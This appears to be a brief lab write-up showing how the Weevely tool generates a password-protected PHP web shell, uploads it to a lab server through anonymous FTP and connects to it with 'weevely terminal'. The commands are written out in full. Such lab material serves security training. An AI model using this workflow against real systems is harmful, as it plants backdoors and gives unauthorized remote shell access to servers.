## Weevely
Weevely has three basic commands: `terminal`, `session`, and `generate`. You can use the `generate` command to create a new PHP web shell. This is done by running `weevely generate $password $file_name`. In this lab, the command was `weevely generate TopSecret! navarro_weevely.php`. Once the web shell is created you can then put it on the target server. For this lab anonymous FTP was used to upload the file to `[http://10.0.5.25/upload/navarro_weevely.php](http://10.0.5.25/upload/navarro_weevely.php)`. Next using the command `weevely terminal http://10.0.5.25/upload/navarro_weevely.php TopSecret!` we are able to connect to the session as shown in the figure below. 

![Untitled](https://user-images.githubusercontent.com/36739730/200148163-c79d05c6-dd33-4d2d-af41-8b672c6bb467.png)

For more information on this tool visit the Kali documentation at the link below. 

[https://www.kali.org/tools/weevely/](https://www.kali.org/tools/weevely/)